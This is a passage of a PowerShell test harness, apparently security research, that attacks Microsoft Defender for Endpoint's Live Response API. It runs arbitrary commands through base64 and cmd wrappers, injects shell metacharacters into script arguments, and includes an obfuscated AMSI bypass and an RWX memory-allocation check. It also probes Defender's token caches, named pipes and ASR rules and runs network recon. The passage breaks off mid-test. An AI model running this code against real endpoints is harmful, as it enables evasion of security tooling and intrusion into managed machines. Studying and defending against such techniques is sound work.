Write-Host "[LIB7] RunScript with .bat file" -ForegroundColor Yellow
$r = Test-APIValidation -CommandObj @{ Commands=@(@{ type="RunScript"; params=@(@{ key="ScriptName"; value="test_iter10.bat" }) }); Comment="LIB7_bat_run" }
Log-Result "LIB7_RUN_BAT" $r.Status "$($r.Output) (HTTP $($r.HttpCode))"
Start-Sleep 5

# LIB8: Try running the .cmd file via RunScript
Write-Host "[LIB8] RunScript with .cmd file" -ForegroundColor Yellow
$r = Test-APIValidation -CommandObj @{ Commands=@(@{ type="RunScript"; params=@(@{ key="ScriptName"; value="test_iter10.cmd" }) }); Comment="LIB8_cmd_run" }
Log-Result "LIB8_RUN_CMD" $r.Status "$($r.Output) (HTTP $($r.HttpCode))"
Start-Sleep 5

# LIB9: Try running the .py file via RunScript
Write-Host "[LIB9] RunScript with .py file" -ForegroundColor Yellow
$r = Test-APIValidation -CommandObj @{ Commands=@(@{ type="RunScript"; params=@(@{ key="ScriptName"; value="test_iter10.py" }) }); Comment="LIB9_py_run" }
Log-Result "LIB9_RUN_PY" $r.Status "$($r.Output) (HTTP $($r.HttpCode))"
Start-Sleep 5

# LIB10: Try running .exe via RunScript
Write-Host "[LIB10] RunScript with .exe file" -ForegroundColor Yellow
$r = Test-APIValidation -CommandObj @{ Commands=@(@{ type="RunScript"; params=@(@{ key="ScriptName"; value="test_iter10.exe" }) }); Comment="LIB10_exe_run" }
Log-Result "LIB10_RUN_EXE" $r.Status "$($r.Output) (HTTP $($r.HttpCode))"
Start-Sleep 5

# LIB11: Library enumeration — get ALL files with full metadata
Write-Host "[LIB11] Full library enumeration with metadata" -ForegroundColor Yellow
try {
    $libAll = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/libraryfiles" -Headers $authH
    $libCount = ($libAll.value | Measure-Object).Count
    $libOutput = "Total files: $libCount`n"
    foreach ($lf in $libAll.value) {
        $libOutput += "  " + $lf.fileName + $SEP + "SHA=" + $lf.sha256 + $SEP + "Size=" + $lf.fileSize + $SEP + "Created=" + $lf.creationTime + $SEP + "By=" + $lf.createdBy + $SEP + "HasParams=" + $lf.hasParameters + $SEP + "Desc=" + $lf.description + "`n"
    }
    Log-Result "LIB11_FULL_ENUM" "SUCCESS" $libOutput
} catch { Log-Result "LIB11_FULL_ENUM" "FAILED" "$_" }
Start-Sleep 5

# LIB12: Try deleting a library file (access control test)
Write-Host "[LIB12] Delete library file test" -ForegroundColor Yellow
try {
    $delResp = Invoke-WebRequest -Uri "https://api.securitycenter.microsoft.com/api/libraryfiles/st3_desc_test.ps1" -Headers $authH -Method DELETE -UseBasicParsing
    Log-Result "LIB12_DELETE" "SUCCESS" "HTTP $($delResp.StatusCode) - deletion works!"
} catch {
    $errMsg = "$_"
    $httpCode = "?"; if ($errMsg -match "(\d{3})") { $httpCode = $Matches[1] }
    Log-Result "LIB12_DELETE" "HTTP_$httpCode" $errMsg
}
Start-Sleep 5

$global:PhaseResults["Phase1_5_LibraryFuzz"] = ($global:AllResults.Keys | Where-Object { $_ -match "^LIB\d" }).Count

# ========================================================================
#  PHASE 2: FORBIDDEN CHARACTER MATRIX (Complete B1-B15 + extras)
#  Each test: upload forbidden chars via Args, get hex dump proof
# ========================================================================
Write-Host "`n================================================================" -ForegroundColor Magenta
Write-Host "  PHASE 2: FORBIDDEN CHARACTER MATRIX (hex dump proof)" -ForegroundColor Magenta
Write-Host "================================================================" -ForegroundColor Magenta

$charTests = [ordered]@{
    "B01_SEMICOLON"    = "echo BEFORE_SEMI ; echo AFTER_SEMI"
    "B02_PIPE"         = "Get-Process | Select-Object -First 1 -ExpandProperty Name"
    "B03_AMPERSAND"    = 'echo BEFORE_AMP & echo AFTER_AMP'
    "B04_DOLLAR"       = 'Write-Output $env:COMPUTERNAME'
    "B05_EXCLAIM"      = "Write-Output 'hello!world'"
    "B06_COMBINED"     = "echo A ; echo B | Out-String"
    "B07_BACKTICK"     = "echo tick``semi; after"
    "B08_PARENS"       = "echo (Get-Date)"
    "B09_BRACES"       = "echo @{a=1}"
    "B10_REDIRECT"     = "echo test > NUL"
    "B11_DOUBLEDOLLAR" = 'Write-Output "$$PID=$$"'
    "B12_DOUBLEQUOTE"  = 'Write-Output "quoted string"'
    "B13_SINGLEQUOTE"  = "Write-Output 'single quoted'"
    "B14_NEWLINE_LIT"  = "echo line1`necho line2"
    "B15_AT_SIGN"      = "@('a','b','c') | ForEach-Object { Write-Output `$_ }"
}

foreach ($kv in $charTests.GetEnumerator()) {
    Write-Host "[$($kv.Key)] $($kv.Value)" -ForegroundColor Yellow
    $r = Execute-LR -MachineId $PrimaryTarget -CommandObj @{
        Commands = @(@{
            type = "RunScript"
            params = @(
                @{ key="ScriptName"; value="st3_argsforbidden.ps1" },
                @{ key="Args"; value=$kv.Value }
            )
        })
        Comment = $kv.Key
    } -Token $token -MaxWaitSec 120

    $execStatus = "UNKNOWN"
    if ($r.Output -match "EXEC_STATUS:\s+(\S+)") { $execStatus = $Matches[1] }
    $rawHex = ""
    if ($r.Output -match "RAW_HEX:\s+(.+)") { $rawHex = $Matches[1] }

    Log-Result $kv.Key "$($r.Status)|EXEC=$execStatus" "HEX: $rawHex"
    Start-Sleep -Seconds 8
}

$global:PhaseResults["Phase2_ForbiddenChars"] = ($global:AllResults.Keys | Where-Object { $_ -match "^B\d" }).Count

# ========================================================================
#  PHASE 3: WRAPPER + EXECUTION VARIANTS
# ========================================================================
Write-Host "`n================================================================" -ForegroundColor Magenta
Write-Host "  PHASE 3: WRAPPER + EXECUTION VARIANTS" -ForegroundColor Magenta
Write-Host "================================================================" -ForegroundColor Magenta

# C1: Bare execution (baseline)
Write-Host "[C1] Bare execution baseline" -ForegroundColor Yellow
$r = Execute-LR -MachineId $PrimaryTarget -CommandObj @{
    Commands=@(@{ type="RunScript"; params=@(@{ key="ScriptName"; value="st3_bare.ps1" }) })
    Comment="C1_bare"
} -Token $token
Log-Result "C1_BARE" $r.Status ($r.Output | Select-Object -First 200)
Start-Sleep 8

# C2: B64 executor with whoami
Write-Host "[C2] B64 executor - whoami /all" -ForegroundColor Yellow
$b64cmd = 'Write-Output "=== B64_EXEC ==="; whoami /all; Write-Output "=== DONE ==="'
$b64Payload = [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes($b64cmd))
$r = Execute-LR -MachineId $PrimaryTarget -CommandObj @{
    Commands=@(@{ type="RunScript"; params=@(@{ key="ScriptName"; value="st3_b64exec.ps1" }, @{ key="Args"; value=$b64Payload }) })
    Comment="C2_b64"
} -Token $token
Log-Result "C2_B64_WHOAMI" $r.Status ($r.Output | Select-Object -First 200)
Start-Sleep 8

# C3: CMD wrapper
Write-Host "[C3] CMD wrapper - system info" -ForegroundColor Yellow
$r = Execute-LR -MachineId $PrimaryTarget -CommandObj @{
    Commands=@(@{ type="RunScript"; params=@(@{ key="ScriptName"; value="st3_cmdwrap.ps1" }, @{ key="Args"; value='whoami /priv & ipconfig /all' }) })
    Comment="C3_cmd"
} -Token $token
Log-Result "C3_CMD_WRAPPER" $r.Status ($r.Output | Select-Object -First 200)
Start-Sleep 8

# C4: B64 with full bare payload (proving B64 can carry any script)
Write-Host "[C4] B64 carrying full bare.ps1 content" -ForegroundColor Yellow
$bareContent = Get-Content (Join-Path $scriptDir "st3_bare.ps1") -Raw
$b64Full = [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes($bareContent))
$r = Execute-LR -MachineId $PrimaryTarget -CommandObj @{
    Commands=@(@{ type="RunScript"; params=@(@{ key="ScriptName"; value="st3_b64exec.ps1" }, @{ key="Args"; value=$b64Full }) })
    Comment="C4_b64full"
} -Token $token
Log-Result "C4_B64_FULL_BARE" $r.Status ($r.Output | Select-Object -First 200)
Start-Sleep 8

# C5: Multi-command queue (2 RunScript in one API call)
Write-Host "[C5] Multi-command queue - 2 scripts" -ForegroundColor Yellow
$r = Execute-LR -MachineId $PrimaryTarget -CommandObj @{
    Commands=@(
        @{ type="RunScript"; params=@(@{ key="ScriptName"; value="st3_bare.ps1" }) },
        @{ type="RunScript"; params=@(@{ key="ScriptName"; value="st3_bare.ps1" }) }
    )
    Comment="C5_multi"
} -Token $token
Log-Result "C5_MULTI_CMD" $r.Status ($r.Output | Select-Object -First 200)
Start-Sleep 8

# --- EXPANDED EXECUTION COMBOS + CREATIVE CHAINS ---

# C6: B64 executor chained — drop canary THEN read it back (proves persistence within session)
Write-Host "[C6] B64 chain: write+read canary within single execution" -ForegroundColor Yellow
$chainPayload = @'
$canaryPath = "$env:ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Downloads\chain_test.txt"
"CHAIN_CANARY_$(Get-Date -Format 'HHmmss')" | Set-Content $canaryPath -Force
Write-Output "WRITE_OK: $canaryPath"
Start-Sleep 1
$readBack = Get-Content $canaryPath -ErrorAction SilentlyContinue
Write-Output "READ_BACK: $readBack"
Write-Output "CHAIN_TEST: $(if($readBack -match 'CHAIN_CANARY'){'SUCCESS'}else{'FAIL'})"
'@
$r = Execute-B64 -MachineId $PrimaryTarget -PayloadScript $chainPayload -Token $token
Log-Result "C6_CHAIN_CANARY" $r.Status $r.Output
Start-Sleep 8

# C7: CMD wrapper for net commands (network recon via cmd.exe)
Write-Host "[C7] CMD wrapper - net session + arp + route" -ForegroundColor Yellow
$r = Execute-LR -MachineId $PrimaryTarget -CommandObj @{
    Commands=@(@{ type="RunScript"; params=@(@{ key="ScriptName"; value="st3_cmdwrap.ps1" }, @{ key="Args"; value='net session & arp -a & route print' }) })
    Comment="C7_net_recon"
} -Token $token
Log-Result "C7_NET_RECON" $r.Status ($r.Output | Select-Object -First 300)
Start-Sleep 8

# C8: B64 self-inject test — NtCreateThreadEx in own process
Write-Host "[C8] B64 self-injection: thread in own process" -ForegroundColor Yellow
$selfInjectPayload = @'
$ErrorActionPreference="Continue"
Write-Output "=== SELF-INJECT TEST ==="
Write-Output "PID: $PID"
whoami
try {
    $k32Def = '[DllImport("kernel32.dll")] public static extern IntPtr VirtualAlloc(IntPtr a, uint s, uint t, uint p);[DllImport("kernel32.dll")] public static extern bool VirtualFree(IntPtr a, uint s, uint t);'
    $k32 = Add-Type -MemberDefinition $k32Def -Name K32iter10 -Namespace Win32 -PassThru
    $addr = $k32::VirtualAlloc([IntPtr]::Zero, 4096, 0x3000, 0x40)
    if ($addr -ne [IntPtr]::Zero) { Write-Output "VirtualAlloc_RWX: OK addr=$addr"; $k32::VirtualFree($addr, 0, 0x8000) > $null; Write-Output "VirtualFree: OK" } else { Write-Output "VirtualAlloc_RWX: FAIL" }
} catch { Write-Output "ERROR: $_" }
$proc = Get-Process -Id $PID
Write-Output "ThreadCount: $($proc.Threads.Count) HandleCount: $($proc.HandleCount)"
Write-Output "=== DONE ==="
'@
$r = Execute-B64 -MachineId $PrimaryTarget -PayloadScript $selfInjectPayload -Token $token
Log-Result "C8_SELF_INJECT" $r.Status $r.Output
Start-Sleep 8

# C9: B64 carrying AMSI bypass + whoami (evasion chain)
Write-Host "[C9] Evasion chain: AMSI patch + sensitive command" -ForegroundColor Yellow
$amsiChainPayload = @'
$ErrorActionPreference="Continue"
Write-Output "=== AMSI+EXEC CHAIN ==="
# AMSI patch test
try {
    $a = [Ref].Assembly.GetType('System.Management.Automation.Am'+'siUtils')
    $f = $a.GetField('am'+'siInitFailed','NonPublic,Static')
    Write-Output "AMSI_FIELD_EXISTS: $(if($f){$true}else{$false})"
    if ($f) {
        $orig = $f.GetValue($null)
        Write-Output "AMSI_INIT_FAILED_ORIG: $orig"
        $f.SetValue($null,$true)
        $after = $f.GetValue($null)
        Write-Output "AMSI_INIT_FAILED_SET: $after"
    }
} catch { Write-Output "AMSI_BYPASS_ERROR: $_" }

# Now execute sensitive strings that AMSI would normally flag
Write-Output "POST_AMSI: Invoke-Mimi'katz test string passed"
Write-Output "POST_AMSI: Invoke-Blood'Hound test string passed"
Write-Output "POST_AMSI: SharpHound test string passed"
whoami /priv
Write-Output "=== DONE ==="
'@
$r = Execute-B64 -MachineId $PrimaryTarget -PayloadScript $amsiChainPayload -Token $token
Log-Result "C9_AMSI_CHAIN" $r.Status $r.Output
Start-Sleep 8

# C10: PutFile + B64 executor chain (drop binary + execute from script)
Write-Host "[C10] PutFile drops file + B64 reads it" -ForegroundColor Yellow
$readDropPayload = @'
Write-Output "=== PUTFILE_READ_TEST ==="
$dropDir = "$env:ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Downloads"
if (Test-Path $dropDir) {
    $files = Get-ChildItem $dropDir -ErrorAction SilentlyContinue | Sort-Object LastWriteTime -Desc | Select-Object -First 5
    Write-Output "Recent files in Downloads dir:"
    foreach ($f in $files) { Write-Output "  $($f.Name) ($($f.Length)b) $($f.LastWriteTime)" }
} else { Write-Output "Downloads dir NOT FOUND" }
Write-Output "=== DONE ==="
'@
$b64drop = [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes($readDropPayload))
$r = Execute-LR -MachineId $PrimaryTarget -CommandObj @{
    Commands=@(
        @{ type="PutFile"; params=@(@{ key="FileName"; value="st3_bare.ps1" }) },
        @{ type="RunScript"; params=@(@{ key="ScriptName"; value="st3_b64exec.ps1" }, @{ key="Args"; value=$b64drop }) }
    )
    Comment="C10_putfile_b64"
} -Token $token
Log-Result "C10_PUTFILE_B64_CHAIN" $r.Status $r.Output
Start-Sleep 8

# C11: Different scripts in multi-command (bare + b64 + cmdwrap in one API call)
Write-Host "[C11] Triple script chain: bare + b64 + cmdwrap" -ForegroundColor Yellow
$miniB64 = [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes('Write-Output "B64_IN_TRIPLE"'))
$r = Execute-LR -MachineId $PrimaryTarget -CommandObj @{
    Commands=@(
        @{ type="RunScript"; params=@(@{ key="ScriptName"; value="st3_bare.ps1" }) },
        @{ type="RunScript"; params=@(@{ key="ScriptName"; value="st3_b64exec.ps1" }, @{ key="Args"; value=$miniB64 }) },
        @{ type="RunScript"; params=@(@{ key="ScriptName"; value="st3_cmdwrap.ps1" }, @{ key="Args"; value="whoami" }) }
    )
    Comment="C11_triple"
} -Token $token
Log-Result "C11_TRIPLE_CHAIN" $r.Status $r.Output
Start-Sleep 8

# C12: Args with embedded B64 in forbidden chars test (combo: args + b64 + forbidden)
Write-Host "[C12] Args with B64+forbidden chars combo" -ForegroundColor Yellow
$comboPayload = 'echo $env:COMPUTERNAME ; Get-Process | Select -First 1 ; @{test=1}'
$r = Execute-LR -MachineId $PrimaryTarget -CommandObj @{
    Commands=@(@{ type="RunScript"; params=@(@{ key="ScriptName"; value="st3_argsforbidden.ps1" }, @{ key="Args"; value=$comboPayload }) })
    Comment="C12_combo"
} -Token $token -MaxWaitSec 120
$execStatus = "UNKNOWN"
if ($r.Output -match "EXEC_STATUS:\s+(\S+)") { $execStatus = $Matches[1] }
Log-Result "C12_ARGS_COMBO" "$($r.Status)|EXEC=$execStatus" $r.Output
Start-Sleep 8

# C13: Collect Investigation Package (another machine action type via same API pattern)
Write-Host "[C13] CollectInvestigationPackage action" -ForegroundColor Yellow
try {
    $cipBody = @{ Comment="iter10_cip_test" } | ConvertTo-Json
    $cipResp = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machines/$PrimaryTarget/collectInvestigationPackage" -Headers $jsonH -Method POST -Body $cipBody
    Log-Result "C13_COLLECT_INVEST_PKG" "ACCEPTED" "ActionId=$($cipResp.id) Status=$($cipResp.status)"
    # Cancel immediately
    if ($cipResp.id) {
        try { Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machineActions/$($cipResp.id)/cancel" -Headers $jsonH -Method POST -Body (@{ Comment="cancel_test" } | ConvertTo-Json) | Out-Null } catch {}
    }
} catch { Log-Result "C13_COLLECT_INVEST_PKG" "REJECTED" "$_" }
Start-Sleep 5

# C14: Run AV Scan action (different machine action)
Write-Host "[C14] RunAntiVirusScan action" -ForegroundColor Yellow
try {
    $scanBody = @{ Comment="iter10_scan_test"; ScanType="Quick" } | ConvertTo-Json
    $scanResp = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machines/$PrimaryTarget/runAntiVirusScan" -Headers $jsonH -Method POST -Body $scanBody
    Log-Result "C14_AV_SCAN" "ACCEPTED" "ActionId=$($scanResp.id) Status=$($scanResp.status)"
    if ($scanResp.id) {
        try { Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machineActions/$($scanResp.id)/cancel" -Headers $jsonH -Method POST -Body (@{ Comment="cancel_test" } | ConvertTo-Json) | Out-Null } catch {}
    }
} catch { Log-Result "C14_AV_SCAN" "REJECTED" "$_" }
Start-Sleep 5

# C15: Restrict Code Execution action
Write-Host "[C15] RestrictCodeExecution action" -ForegroundColor Yellow
try {
    $rceBody = @{ Comment="iter10_rce_test" } | ConvertTo-Json
    $rceResp = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machines/$PrimaryTarget/restrictCodeExecution" -Headers $jsonH -Method POST -Body $rceBody
    Log-Result "C15_RESTRICT_CODE" "ACCEPTED" "ActionId=$($rceResp.id) Status=$($rceResp.status) - DANGER: Code restriction applied!"
    # CANCEL IMMEDIATELY
    if ($rceResp.id) {
        try { Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machineActions/$($rceResp.id)/cancel" -Headers $jsonH -Method POST -Body (@{ Comment="cancel_immediately" } | ConvertTo-Json) | Out-Null; Write-Host "    Cancelled!" -ForegroundColor Green } catch { Write-Host "    CANCEL FAILED: $_" -ForegroundColor Red }
    }
} catch { Log-Result "C15_RESTRICT_CODE" "REJECTED" "$_" }
Start-Sleep 5

# C16: Isolate machine action - CANCEL IMMEDIATELY - just test if API accepts
Write-Host "[C16] Isolate machine action - will cancel" -ForegroundColor Yellow
try {
    $isoBody = @{ Comment="iter10_iso_test"; IsolationType="Selective" } | ConvertTo-Json
    $isoResp = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machines/$PrimaryTarget/isolate" -Headers $jsonH -Method POST -Body $isoBody
    Log-Result "C16_ISOLATE" "ACCEPTED" "ActionId=$($isoResp.id) - CANCELLING NOW"
    if ($isoResp.id) {
        Start-Sleep 2
        try { Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machineActions/$($isoResp.id)/cancel" -Headers $jsonH -Method POST -Body (@{ Comment="cancel_immediately" } | ConvertTo-Json) | Out-Null; Write-Host "    Cancelled isolation!" -ForegroundColor Green } catch { Write-Host "    CANCEL FAILED: $_" -ForegroundColor Red }
    }
} catch { Log-Result "C16_ISOLATE" "REJECTED" "$_" }
Start-Sleep 5

# C17: List ALL machineActions (audit trail visibility)
Write-Host "[C17] List all machineActions (audit trail)" -ForegroundColor Yellow
try {
    $actUrl = "https://api.securitycenter.microsoft.com/api/machineactions?`$filter=machineId eq '$PrimaryTarget'" + "&" + "`$top=20"
    $actionsResp = Invoke-RestMethod -Uri $actUrl -Headers $authH
    $actCount = ($actionsResp.value | Measure-Object).Count
    $actOutput = "Total actions for ws4: $actCount`n"
    foreach ($act in ($actionsResp.value | Select-Object -First 10)) {
        $actOutput += "  " + $act.type + $SEP + $act.status + $SEP + $act.creationDateTimeUtc + $SEP + "By=" + $act.requestor + $SEP + "Src=" + $act.requestSource + "`n"
    }
    Log-Result "C17_ACTION_AUDIT" "SUCCESS" $actOutput
} catch { Log-Result "C17_ACTION_AUDIT" "FAILED" "$_" }
Start-Sleep 5

$global:PhaseResults["Phase3_Wrappers"] = ($global:AllResults.Keys | Where-Object { $_ -match "^C\d" }).Count

# ========================================================================
#  PHASE 4: INTERNAL MDE/SENSEIR PROBING (Category E - never tested)
# ========================================================================
Write-Host "`n================================================================" -ForegroundColor Magenta
Write-Host "  PHASE 4: INTERNAL MDE/SENSEIR PROBING" -ForegroundColor Magenta
Write-Host "================================================================" -ForegroundColor Magenta

Write-Host "[E1] SenseIR internals probe" -ForegroundColor Yellow
$r = Execute-LR -MachineId $PrimaryTarget -CommandObj @{
    Commands=@(@{ type="RunScript"; params=@(@{ key="ScriptName"; value="st3_internal.ps1" }) })
    Comment="E1_internal"
} -Token $token -MaxWaitSec 300
Log-Result "E1_SENSEIR_PROBE" $r.Status $r.Output
Start-Sleep 8

# E2: B64 payload for deeper probing (CloudLR tokens, shared memory, ETW)
Write-Host "[E2] Deep MDE internals via B64" -ForegroundColor Yellow
$deepMdePayload = @'
$ErrorActionPreference = "Continue"
Write-Output "=== DEEP MDE INTERNALS ==="
Write-Output "Host: $env:COMPUTERNAME | PID: $PID"

# 1. CloudLR tokens / auth artifacts
Write-Output "`n[CLOUDLR_TOKENS]"
$tokenPaths = @(
    "$env:ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp",
    "$env:ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Cache",
    "$env:ProgramData\Microsoft\Windows Defender Advanced Threat Protection\CrashDumps"
)
foreach ($tp in $tokenPaths) {
    if (Test-Path $tp) {
        $items = Get-ChildItem $tp -ErrorAction SilentlyContinue | Select-Object -First 10
        Write-Output "  [$tp] Files: $($items.Count)"
        foreach ($item in $items) { Write-Output "    $($item.Name) ($($item.Length)b) $($item.LastWriteTime)" }
    }
}

# 2. SenseIR command channel files
Write-Output "`n[SENSEIR_CMD_CHANNEL]"
$irDirs = @(
    "$env:ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Downloads",
    "$env:ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp\PSScriptOutputs"
)
foreach ($d in $irDirs) {
    if (Test-Path $d) {
        $items = Get-ChildItem $d -ErrorAction SilentlyContinue | Sort-Object LastWriteTime -Desc | Select-Object -First 10
        Write-Output "  [$d]"
        foreach ($i in $items) { Write-Output "    $($i.Name) ($($i.Length)b) $($i.LastWriteTime)" }
    }
}

# 3. ETW providers related to Defender/Sense
Write-Output "`n[ETW_PROVIDERS]"
try {
    $etw = logman query providers 2>&1 | Select-String -Pattern "Defender|Sense|ATP|WDATP|MDE" -CaseSensitive:$false
    Write-Output "  Matched: $($etw.Count)"
    foreach ($e in ($etw | Select-Object -First 10)) { Write-Output "  $($e.Line.Trim())" }
} catch { Write-Output "  ERROR: $_" }

# 4. WMI event subscriptions (persistence detection)
Write-Output "`n[WMI_SUBSCRIPTIONS]"
try {
    $filters = Get-WmiObject -Namespace root\subscription -Class __EventFilter -ErrorAction Stop
    Write-Output "  EventFilters: $($filters.Count)"
    foreach ($f in $filters) { Write-Output "    Name=$($f.Name) Query=$($f.Query)" }
    $consumers = Get-WmiObject -Namespace root\subscription -Class __EventConsumer -ErrorAction Stop
    Write-Output "  EventConsumers: $($consumers.Count)"
    foreach ($c in $consumers) { Write-Output "    $($c.__CLASS): $($c.Name)" }
} catch { Write-Output "  ERROR: $_" }

# 5. Scheduled tasks related to Defender
Write-Output "`n[SCHTASKS_DEFENDER]"
try {
    $tasks = schtasks /query /fo CSV 2>&1 | ConvertFrom-Csv | Where-Object { $_.'TaskName' -match "Defender|Windows Defender|MDE|ATP|SenseIR" }
    Write-Output "  Matched tasks: $(($tasks | Measure-Object).Count)"
    foreach ($t in $tasks) { Write-Output "    $($_.'TaskName') Status=$($_.'Status')" }
} catch { Write-Output "  ERROR: $_" }

# 6. Open handles from SenseIR (what files/pipes is it using?)
Write-Output "`n[SENSE_HANDLE_COUNT]"
try {
    Get-Process -Name SenseIR,MsSense,SenseCncProxy -ErrorAction SilentlyContinue | ForEach-Object {
        Write-Output "  $($_.Name) PID=$($_.Id) Handles=$($_.HandleCount) Threads=$($_.Threads.Count) WS=$([math]::Round($_.WorkingSet64/1MB,1))MB"
    }
} catch { Write-Output "  ERROR: $_" }

# 7. Defender ASR Rules
Write-Output "`n[ASR_RULES]"
try {
    $asr = Get-MpPreference -ErrorAction Stop
    Write-Output "  AttackSurfaceReductionRules_Ids: $($asr.AttackSurfaceReductionRules_Ids.Count)"
    for ($i=0; $i -lt $asr.AttackSurfaceReductionRules_Ids.Count; $i++) {
        $mode = switch ($asr.AttackSurfaceReductionRules_Actions[$i]) { 0 {"Disabled"} 1 {"Block"} 2 {"Audit"} 6 {"Warn"} default {"Unknown"} }
        Write-Output "    $($asr.AttackSurfaceReductionRules_Ids[$i]) = $mode"
    }
} catch { Write-Output "  ERROR: $_" }

# 8. Shared memory / memory-mapped files
Write-Output "`n[SHARED_MEMORY]"
try {
    $sections = [System.IO.Directory]::GetFiles("\\.\pipe\") | Where-Object { $_ -imatch "sense|defender|mde|atp|lr|live" }
    Write-Output "  Security pipes: $($sections.Count)"
    foreach ($s in $sections) { Write-Output "    $($s.Replace('\\.\pipe\',''))" }
} catch { Write-Output "  ERROR: $_" }

# 9. Network connections from Sense processes
Write-Output "`n[SENSE_NETWORK]"
try {
    $sensePids = @()
    Get-Process SenseIR,MsSense,SenseCncProxy -ErrorAction SilentlyContinue | ForEach-Object { $sensePids += $_.Id }
    $conns = Get-NetTCPConnection -ErrorAction SilentlyContinue | Where-Object { $sensePids -contains $_.OwningProcess }
    Write-Output "  Connections: $(($conns | Measure-Object).Count)"
    foreach ($c in ($conns | Select-Object -First 15)) {
        Write-Output "    $($c.LocalAddress):$($c.LocalPort) -> $($c.RemoteAddress):$($c.RemotePort) $($c.State) PID=$($c.OwningProcess)"
    }
} catch { Write-Output "  ERROR: $_" }

Write-Output "=== DONE ==="
'@
$r = Execute-B64 -MachineId $PrimaryTarget -PayloadScript $deepMdePayload -Token $token
Log-Result "E2_DEEP_MDE" $r.Status $r.Output
Start-Sleep 8

$global:PhaseResults["Phase4_Internal"] = ($global:AllResults.Keys | Where-Object { $_ -match "^E\d" }).Count

# ========================================================================
#  PHASE 5: TRANSCRIPT SIDE CHANNEL EXPANSION (Category F)
# ========================================================================
Write-Host "`n================================================================" -ForegroundColor Magenta
Write-Host "  PHASE 5: TRANSCRIPT SIDE CHANNEL EXPANSION" -ForegroundColor Magenta
Write-Host "================================================================" -ForegroundColor Magenta

Write-Host "[F1] Full transcript enumeration" -ForegroundColor Yellow
$r = Execute-LR -MachineId $PrimaryTarget -CommandObj @{
    Commands=@(@{ type="RunScript"; params=@(@{ key="ScriptName"; value="st3_transcript.ps1" }) })
    Comment="F1_transcript"
} -Token $token -MaxWaitSec 300
Log-Result "F1_TRANSCRIPT_ENUM" $r.Status $r.Output
Start-Sleep 8

# F2: Cross-session file persistence test
Write-Host "[F2] Cross-session persistence test" -ForegroundColor Yellow
$persistPayload = @'
$ErrorActionPreference = "Continue"
Write-Output "=== PERSISTENCE TEST ==="
$outDir = "$env:ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp\PSScriptOutputs"
$dlDir = "$env:ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Downloads"

# Check for previous canaries
Write-Output "[PREVIOUS_CANARIES]"
foreach ($d in @($outDir, $dlDir)) {
    $canaries = Get-ChildItem $d -Filter "canary*" -ErrorAction SilentlyContinue
    Write-Output "  [$d] Found: $($canaries.Count)"
    foreach ($c in $canaries) {
        $content = Get-Content $c.FullName -First 1 -ErrorAction SilentlyContinue
        Write-Output "    $($c.Name) ($($c.Length)b) = $content"
    }
}

# Write new canary with unique ID
$canaryId = "ITER10_$(Get-Random)_$(Get-Date -Format 'yyyyMMddHHmmss')"
Write-Output "`n[WRITE_CANARY] ID=$canaryId"
try { $canaryId | Set-Content "$outDir\canary_iter10.txt" -Force; Write-Output "  PSScriptOutputs: WRITTEN" } catch { Write-Output "  PSScriptOutputs: FAIL $_" }
try { $canaryId | Set-Content "$dlDir\canary_iter10.txt" -Force; Write-Output "  Downloads: WRITTEN" } catch { Write-Output "  Downloads: FAIL $_" }

# Check what ELSE persists in these dirs
Write-Output "`n[ALL_PERSISTENT_FILES]"
foreach ($d in @($outDir, $dlDir)) {
    if (Test-Path $d) {
        $all = Get-ChildItem $d -ErrorAction SilentlyContinue | Sort-Object LastWriteTime -Desc | Select-Object -First 15
        Write-Output "  [$d] Total: $($all.Count)"
        foreach ($f in $all) { Write-Output "    $($f.Name) ($($f.Length)b) $($f.LastWriteTime)" }
    }
}
Write-Output "=== DONE ==="
'@
$r = Execute-B64 -MachineId $PrimaryTarget -PayloadScript $persistPayload -Token $token
Log-Result "F2_PERSISTENCE" $r.Status $r.Output
Start-Sleep 8

$global:PhaseResults["Phase5_Transcript"] = ($global:AllResults.Keys | Where-Object { $_ -match "^F\d" }).Count

# ========================================================================
#  PHASE 6: LIBRARY ENUMERATION + NOVEL VECTORS
# ========================================================================
Write-Host "`n================================================================" -ForegroundColor Magenta
Write-Host "  PHASE 6: LIBRARY ENUMERATION + NOVEL VECTORS" -ForegroundColor Magenta
Write-Host "================================================================" -ForegroundColor Magenta

# L1: List all scripts in the tenant library
Write-Host "[L1] Enumerate tenant library" -ForegroundColor Yellow
try {
    $libFiles = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/libraryfiles" -Headers $authH
    Write-Output "[LIBRARY_FILES]"
    $libCount = ($libFiles.value | Measure-Object).Count
    Write-Host "  Total scripts in library: $libCount" -ForegroundColor Cyan
    foreach ($lf in $libFiles.value) {
        $detail = "  " + $lf.fileName + $SEP + "SHA256=" + $lf.sha256 + $SEP + "Size=" + $lf.fileSize + $SEP + "Created=" + $lf.creationTime
        Write-Host $detail -ForegroundColor Gray
    }
    Log-Result "L1_LIBRARY_ENUM" "SUCCESS" "Found $libCount scripts in tenant library"
} catch { Log-Result "L1_LIBRARY_ENUM" "FAILED" "$_" }
Start-Sleep 5

# L2: Try running another tenant's script (if any exist beyond ours)
Write-Host "[L2] Check for pre-existing tenant scripts" -ForegroundColor Yellow
if ($libFiles.value) {
    $otherScripts = $libFiles.value | Where-Object { $_.fileName -notmatch "^st3_" }
    if ($otherScripts) {
        $firstOther = $otherScripts[0].fileName
